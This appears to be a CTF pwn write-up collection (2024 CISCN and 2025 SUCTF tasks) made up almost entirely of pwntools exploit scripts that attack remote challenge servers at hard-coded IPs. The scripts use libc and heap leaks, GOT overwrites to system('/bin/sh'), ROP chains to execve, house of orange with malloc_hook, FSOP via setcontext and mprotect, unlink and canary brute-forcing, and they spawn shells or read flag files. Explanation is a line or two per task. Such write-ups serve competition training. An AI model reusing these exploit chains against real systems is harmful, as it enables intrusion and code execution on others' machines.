
def run():
	if(local):
		return process(elf_path)
	return remote('139.224.62.61',32273)

def show(idx):
	sl(b'1300')
	sleep(0.1)
	sl(tbs(idx))

def edit(idx,content):
	sl(b'2064')
	sleep(0.1)
	sl(tbs(idx))
	sleep(0.1)
	sl(content)

def add(idx,size,content):
	sl(b'276')
	sleep(0.1)
	sl(tbs(idx))
	sleep(0.1)
	sl(tbs(size))
	sleep(0.1)
	sl(content)

def free(idx):
	sl(b'6425')
	sleep(0.1)
	sl(tbs(idx))

p=run()

add(1,24,b'/bin/sh')

show(-1460)
libc.address=u64(p.recv(6).ljust(8,b'\x00'))-libc.sym['_IO_2_1_stderr_']
#p.recv()
leak('libc',libc.address)

system=libc.sym['system']
#dbg()
edit(-1438,p32(0x404000))

edit(-1477,p64(system))
sleep(0.3)
free(1)
irt()
```

# 2024ciscn-gostack

cgo栈溢出题,没啥好说的,

唯一需要注意的就是需要修复栈上变量

**exp**

```py
from pwn import*

elf_path='./gostack'

libc=ELF('/home/aichch/glibc-all-in-one/libs/2.37-0ubuntu2_amd64/libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

#context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
ra  =lambda time=0.5				:p.recvall(timeout=time)
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=0

def run():
	if(local):
		return process(elf_path)
	return remote('8.147.131.196',38305)

p=run()
#dbg()
syscall=p64(0x4616c9)
pop_rax=p64(0x40f984)# pop rax; ret;
pop_rsi=p64(0x42138a)#pop rsi; ret;
pop_rdx=p64(0x4944ec)#pop rdx; ret;
mov_rdi_rdx=p64(0x4142f0)#mov rdi, rdx; mov rbp, qword ptr [rsp + 0x10]; add rsp, 0x18; ret;

payload=b'a'*256+p64(0x5401a0)+p64(1000)+p64(1000)+b'a'*184
payload+=pop_rsi+p64(0x5491a0)+pop_rdx+p64(0)+mov_rdi_rdx+b'b'*0x18
payload+=pop_rdx+p64(16)+pop_rax+p64(0)+syscall
payload+=pop_rsi+p64(0)+pop_rdx+p64(0x5491a0)+mov_rdi_rdx+b'c'*0x18
payload+=pop_rdx+p64(0)+pop_rax+p64(0x3b)+syscall+p64(0x6666)
sla(b'Input your magic message :',payload)

sleep(0.1)
s(b'/bin/sh\x00')
irt()
```

# 2024ciscn-orange_cat_diary

有一个越界写7个字节,先house_of_organe然后直接修改malloc_hook就是了

**exp:**

```py
from pwn import*

elf_path='./orange_cat_diary'

libc=ELF('./libc-2.23.so',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
ra  =lambda time=0.5				:p.recvall(timeout=time)
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=0

def run():
	if(local):
		return process(elf_path)
	return remote('8.147.131.163',36115)

p=run()

def menu(cho):
	sla(b'Please input your choice:',tbs(cho))

def add(size,content):
	menu(1)
	sla(b'length of the diary content:',tbs(size))
	sa(b'Please enter the diary content:',content)

def show():
	menu(2)

def delete():
	menu(3)

def edit(size,content):
	menu(4)
	sla(b'Please input the length of the diary content:',tbs(size))
	sa(b'enter the diary content:',content)#more 7

sla(b'tell me your name.',b'ixout')
add(0x1f8,b'aaaaaa')
edit(0x1fb,b'a'*0x1f8+b'\x01\x0e\0')
add(0xe00,b'abbbb')
add(0xf8,b'\0')
show()
libc.address=u64(p.recv(6).ljust(8,b'\x00'))-0x3c5100
leak('libc',libc.address)
add(0x68,b'ddd')
delete()
fake=libc.address+0x3C4AED
one=libc.address+0xf03a4
edit(0x20,p64(fake))
add(0x68,b'aaaa')
add(0x68,b'c'*0x13+p64(one))
#dbg()
menu(1)
sla(b'length of the diary content:',tbs(30))
irt()
```

# 2024ciscn-ezheap

同样是越界写,fsop即可

```py
from pwn import*

elf_path='./EzHeap'

libc=ELF('./libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
ra  =lambda time=0.5				:p.recvall(timeout=time)
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=0

def run():
	if(local):
		return process(elf_path)
	return remote('8.147.132.163',12640)

p=run()

def menu(idx):
	sla(b'choice >> ',tbs(idx))

def add(size,content):
	menu(1)
	sla(b'size:',tbs(size))
	sa(b'content:',content)

def delete(idx):
	menu(2)
	sla(b'idx:',tbs(idx))

def edit(idx,size,content):
	menu(3)
	sla(b'idx:',tbs(idx))
	sla(b'size:',tbs(size))
	sa(b'content:',content)

def show(idx):
	menu(4)
	sla(b'idx:',tbs(idx))
	ru(b'content:')

add(0xf0,b'0000')

add(0xf0,b'1111')
delete(1)
edit(0,0x100,b'd'*0x100)
show(0)

ru(b'd'*0x100)
heapbase=(u64(r(5).ljust(8,b'\0'))<<12)-0x2000
leak('heap',heapbase)
edit(0,0x100,b'd'*0xf8+p64(0x101))

add(0x100,b'1111')

  # rax2_addr

add(0x410,b'2222')
add(0x1a0,b'3333')
add(0x1a0,b'4444')
add(0x1a0,b'5555')
add(0x1a0,b'6666')
add(0xf0,b'777')
add(0xf0,b'888')
add(0xf0,b'9999')
add(0xf0,b'10')
add(0xf0,b'11')
add(0xf0,b'12')
add(0xf0,b'13')
add(0xf0,b'14')

delete(2)
edit(1,0x110,b'1'*0x110)
show(1)
ru(b'1'*0x110)
libc.address=u64(r(6).ljust(8,b'\0'))-0x21ace0
leak('libc',libc.address)

edit(1,0x110,b'1'*0x108+p64(0x421))

delete(14)
delete(13)

listall=libc.sym['_IO_list_all']
stdout=libc.sym['_IO_2_1_stdout_']
mprotect=libc.sym['mprotect']
setcon=libc.address+0x53A1D
wfile=libc.address+0x2170c0
edit(12,0x1b8,b'a'*0x100+p64((listall)^((heapbase>>12)+3)))
edit(12,0x1b8,b'a'*0xf8+p64(0x101))
gadget=libc.address+0x167420#mov rdx, qword ptr [rdi + 8]; mov qword ptr [rsp], rax; call qword ptr [rdx + 0x20];
payload = flat(
	{
		0x8:heapbase+0x2a50,
		0x20:setcon,
		0xa0:heapbase+0x2af8,#rsp
		0x68:heapbase+0x2000,#rdi
		0x70:0x1000,
		0x88:7,
		0xa8:mprotect,
	},
	filler = '\x00'
)
shellcode=shellcraft.open('flag')
shellcode+=shellcraft.read(3,heapbase,64)
shellcode+=shellcraft.write(1,heapbase,64)
payload+=p64(0)+p64(heapbase+0x2b00)+asm(shellcode)

fake_io_addr=heapbase+0x2f50 # 伪造的fake_IO结构体的地址
fake_IO_FILE=p64(heapbase+0x2a40)         #_flags=rdi
fake_IO_FILE+=p64(heapbase+0x2a40)
fake_IO_FILE+=p64(0)*6
fake_IO_FILE +=p64(1)+p64(2) # rcx!=0(FSOP)
fake_IO_FILE +=p64(fake_io_addr+0xb0)#_IO_backup_base=rdx
fake_IO_FILE +=p64(gadget)#_IO_save_end=call addr(call setcontext/system)
fake_IO_FILE = fake_IO_FILE.ljust(0x68, b'\x00')
fake_IO_FILE += p64(0)  # _chain
fake_IO_FILE = fake_IO_FILE.ljust(0x88, b'\x00')
fake_IO_FILE += p64(heapbase+0x2000)  # _lock = a writable address
fake_IO_FILE = fake_IO_FILE.ljust(0xa0, b'\x00')
fake_IO_FILE +=p64(fake_io_addr+0x30)#_wide_data,rax1_addr
fake_IO_FILE = fake_IO_FILE.ljust(0xc0, b'\x00')
fake_IO_FILE += p64(1) #mode=1
fake_IO_FILE = fake_IO_FILE.ljust(0xd8, b'\x00')
fake_IO_FILE += p64(wfile+0x30)  # vtable=IO_wfile_jumps+0x10
fake_IO_FILE +=p64(0)*6
fake_IO_FILE += p64(fake_io_addr+0x40)

edit(6,0x1a0,fake_IO_FILE)
edit(3,0x1a0,payload)

add(0xf0,b'4444')

add(0xf0,p64(fake_io_addr))
#dbg()
menu(5)
irt()
```

# 2025SUCTF-Text

可以在mmap出的地址向后32位地址空间任意读,泄露信息,打unlink

```py
from pwn import*
import binascii, struct
import glverm

elf_path = './SU_text'
libc = ELF('./libc.so.6', checksec = False)
elf = ELF(elf_path, checksec = False)
context.binary = elf_path
context.log_level = 'debug'

r   = lambda num=4096            :p.recv(num)
ru  = lambda flag, drop=False    :p.recvuntil(flag, drop)
rl  = lambda                     :p.recvline()
ra  = lambda time=0.5            :p.recvall(timeout = time)
u7f = lambda                     :u64(ru('\x7f')[-6:].ljust(0x8, b'\x00'))
sla = lambda flag, content       :p.sendlineafter(flag, content)
sa  = lambda flag, content       :p.sendafter(flag, content)
sl  = lambda content             :p.sendline(content)
s   = lambda content             :p.send(content)
irt = lambda                     :p.interactive()
tbs = lambda content             :str(content).encode()
leak= lambda name, addr          :log.success('{} = {:#x}'.format(name, addr))
fmt = lambda string              :eval(f"f'''{string}'''", globals()).encode()
cw  = lambda cmd                 :f"cwatch execute '{cmd}'\n"
bp  = lambda dst                 : (
    f"b {dst}\n" if isinstance(dst, str) else
    f"b *$rebase({dst})\n" if dst < 0x3fe000 else f"b *{dst}\n"
)

load_sym = f"loadsym {glverm.get_glibc(load_sym, 'debug')}\n" if (load_sym := "") else "" # load_sym := glibc version
GDB_SC = load_sym + cw('tele $rebase(0x5060) 10')

def dbg(sc = ""):
    LOCAL and (gdb.attach(p, GDB_SC + sc if sc else GDB_SC), pause())

def run():
    return process(elf_path) if LOCAL else remote('1.95.76.73', 10010)

LOCAL = 0
p = run()

def add(idx, size):
	payload = p8(1)
	payload += p8(16)
	payload += p8(idx)
	payload += p32(size)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def dele(idx):
	payload = p8(1)
	payload += p8(17)
	payload += p8(idx)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def write_buf(idx, offset):
	payload = p8(2)
	payload += p8(idx)
	payload += p8(16)
	payload += p8(0x15)
	payload += p32(offset)
	payload += p64(0)
	payload += p8(0)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def show(idx, offset):
	payload = p8(2)
	payload += p8(idx)
	payload += p8(16)
	payload += p8(0x16)
	payload += p32(offset)
	payload += p8(0)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def build_unlink(idx):
	payload = p8(2)
	payload += p8(idx)
	result = bytearray()
	for i in range(0, len(b'a'*0x30), 4):
		result.extend(b'\x11\x10')
		result.extend(b'a'*4)
		result.extend(b'\0'*4)
	payload += result
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x3e0)
	payload += p64(0x410)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x3e8)
	payload += p64(0x420)
	payload += p8(0)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def build_unlink2():
	payload = p8(2)
	payload += p8(1)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x8)
	payload += p64(0x411)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x10)
	payload += p64(code + 0x5078 - 0x18)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x18)
	payload += p64(code + 0x5078 - 0x10)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x20)
	payload += p64(0)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x28)
	payload += p64(0)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x0)
	payload += p64(0)
	payload += p8(0)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def build_rop1():
	payload = p8(2)
	payload += p8(1)
	payload += p8(16)
	payload += p8(0x14)
	payload += p32(0x18)
	payload += p64(stack-0x58)
	payload += p8(0)
	payload += p8(3)
	sa(b'bytes):\n', payload)

def build_rop2(content):
	payload = p8(2)
	payload += p8(1)
	result = bytearray()
	for i in range(0, len(content), 8):
		result.extend(b'\x10\x14')
		result.extend(p32(i))
		result.extend(content[i : i+8])
	payload += result
	payload += p8(0)
	payload += p8(3)
	sa(b'bytes):\n', payload)

add(0, 0x418)
add(1, 0x418)
add(2, 0x418)
add(3, 0x418)
add(4, 0x418)
dele(0)
add(0, 0x418)
show(0, 0x207B28)
libc.address = u64(r(8)) - 0x203B20
show(0, 0x1a38)
stack = u64(r(8))
show(0, 0x2515C0)
code = u64(r(8)) - 0x11a0
show(0, 0x16f8)
heap = u64(r(8)) - 0x10
leak('code', code)
leak('stack', stack)
leak('heap', heap)
leak('libc', libc.address)

payload = p64(0) +p64(0x471)

build_unlink(1)
build_unlink2()

dele(2)

build_rop1()

pop_rdi_ret = libc.address + 0x10f75b
pop_rsi_ret = libc.address + 0x110a4d
pop_rdx_ret = libc.address + 0x162e3a
mprotect = libc.sym['mprotect']
payload = p64(pop_rdi_ret) + p64(stack&0xfffffffffffff000) + p64(pop_rsi_ret) + p64(0x2000)
payload += p64(pop_rdx_ret) + p64(7) + p64(mprotect) + p64(stack-0x18)
payload += asm(shellcraft.open('flag')+shellcraft.read(3, heap, 0x60) + shellcraft.write(1, heap, 0x60))
dbg(bp(0x1f55))
build_rop2(payload)
irt()
```

太久没打都忘了,mprotect的第一个参数需要页对齐

# 2025SUCTF-BABY

栈溢出+shellcode,有一个256的canary爆破

```py
from pwn import*
import binascii, struct
import glverm

elf_path = './ASU1'
libc = ELF('./libc.so.6', checksec = False)
elf = ELF(elf_path, checksec = False)
context.binary = elf_path
context.log_level = 'INFO'

r   = lambda num=4096            :p.recv(num)
ru  = lambda flag, drop=False    :p.recvuntil(flag, drop)
rl  = lambda                     :p.recvline()
ra  = lambda time=0.5            :p.recvall(timeout = time)
u7f = lambda                     :u64(ru('\x7f')[-6:].ljust(0x8, b'\x00'))
sla = lambda flag, content       :p.sendlineafter(flag, content)
sa  = lambda flag, content       :p.sendafter(flag, content)
sl  = lambda content             :p.sendline(content)
s   = lambda content             :p.send(content)
irt = lambda                     :p.interactive()
tbs = lambda content             :str(content).encode()
leak= lambda name, addr          :log.success('{} = {:#x}'.format(name, addr))
fmt = lambda string              :eval(f"f'''{string}'''", globals()).encode()
cw  = lambda cmd                 :f"cwatch execute '{cmd}'\n"
bp  = lambda dst                 : (
    f"b {dst}\n" if isinstance(dst, str) else
    f"b *$rebase({dst})\n" if dst < 0x3fe000 else f"b *{dst}\n"
)

load_sym = f"loadsym {glverm.get_glibc(load_sym, 'debug')}\n" if (load_sym := "") else "" # load_sym := glibc version
GDB_SC = load_sym

def dbg(sc = ""):
    LOCAL and (gdb.attach(p, GDB_SC + sc if sc else GDB_SC), pause())

def run():
    return process(elf_path) if LOCAL else remote('1.95.76.73', 10001)

time = 1
LOCAL = 0
while True:
	p = run()

	sla('请选择操作:', b'1')
	sla('ID:', b'77')
	sa('名称:', b'77')
	sa('特征码值: ', b'6'*42)
	sla('请选择操作:', b'8')
	sla('文件数据:', b'1')
	sla('请输入文件名称', b'6'*4)
	sa('请输入文件内容', b'6'*6)

	sla('请选择操作:', b'5')
	sla('征码值查询', b'6'*11)

	ru(b'6'*42)
	stack = u64(r(6).ljust(8,b'\0'))

	leak('stack',stack)
	shellcode1 = asm(shellcraft.open('flag')) + b"\xEB\x55"
	shellcode2 = asm(shellcraft.read(3, stack, 0x60))+ b"\xeb\x42"
	shellcode3 = asm(shellcraft.write(1, stack, 0x60))
	#dbg(bp(0x401711))
	sla('请选择操作:', b'1')
	sla('ID:', b'78')
	sa('名称:', b'78')
	sa('特征码值: ', shellcode1)
	sla('请选择操作:', b'1')
	sla('ID:', b'79')
	sa('名称:', b'79')
	sa('特征码值: ', shellcode2)
	sla('请选择操作:', b'1')
	sla('ID:', b'80')
	sa('名称:', b'80')
	sa('特征码值: ', shellcode3)

	sla('请选择操作:', b'8')
	sla('文件数据:', b'6')
	sla('请输入文件名称', b'a'*4)
	sa('请输入文件内容', b'a'*9)
	sla('请输入文件名称', b'a'*4)
	sa('请输入文件内容', b'a'*1+b'\0')
	sla('请输入文件名称', b'a'*4)
	sa('请输入文件内容', b'a'*8)
	sla('请输入文件名称', b'a'*3+b'\0')
	sa('请输入文件内容', b'a'*8)
	sla('请输入文件名称', b'a'*4)
	sa('请输入文件内容', b'a'*8+b'\0')
	#dbg(bp(0x4026F3))

	sla('请输入文件名称', b'a'*4)

	es = stack - 0xAE52
	sa('请输入文件内容', p64(0x400F56))
	res = r()
	print(time)
	time += 1
	print(res)
	if b"Good" in r():
		s(b'aaaa')
#		dbg(bp(0x4026F3))
		sa(b'What do you want to do?', p64(es))
		irt()

	p.close()
```
